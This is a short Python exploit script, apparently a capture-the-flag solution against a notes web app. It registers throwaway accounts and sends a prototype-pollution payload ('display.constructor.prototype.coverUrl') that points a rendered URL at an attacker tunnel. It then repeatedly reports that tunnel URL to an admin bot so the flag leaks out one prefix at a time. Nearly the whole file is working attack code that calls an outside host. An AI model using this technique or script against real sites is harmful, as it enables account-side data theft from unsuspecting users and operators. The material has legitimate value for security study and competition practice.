#!/usr/bin/env python3
"""usage: loop.py <instance_url> <tunnel_url> [max_visits] [orchestrator_query]"""
import os, random, string, sys, time, requests

inst, tun = sys.argv[1].rstrip('/'), sys.argv[2].rstrip('/')
maxv = int(sys.argv[3]) if len(sys.argv) > 3 else 25
oq = sys.argv[4] if len(sys.argv) > 4 else 'g=10&w=1&d=2000'      # 1 popup, 10 guesses, 2 s dwell
PF = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'prefix.txt')


def prefix():
    try:
        return open(PF).read().strip()
    except FileNotFoundError:
        return 'nite{'


def pollute():
    s = requests.Session()
    u = 'l' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
    s.post(inst + '/register', data={'username': u, 'password': 'pw' + u}, allow_redirects=False, timeout=20)
    r = s.post(inst + '/notes/new', data={'title': 't', 'content': 'zzhello'}, allow_redirects=False, timeout=20)
    nid = r.headers['Location'].rsplit('/', 1)[1]
    s.patch(f'{inst}/note/{nid}/settings', json={'display.constructor.prototype.coverUrl': tun + '/hit'}, timeout=20)
    return (tun + '/hit') in s.get(inst + '/search', params={'q': 'zz'}, timeout=20).text   # verify


for i in range(maxv):
    p = prefix()
    print(f'[{time.strftime("%H:%M:%S")}] visit {i} prefix={p}', flush=True)
    if p.endswith('}'):
        break
    ok_p = pollute()
    r = requests.post(inst + '/report', data={'url': tun + '/?' + oq}, timeout=20)
    print('  polluted', ok_p, 'report', r.status_code, flush=True)
    time.sleep(38)   # bot: <=10 s goto + 25 s wait; reports sent during a visit are dropped
print('FINAL', prefix())
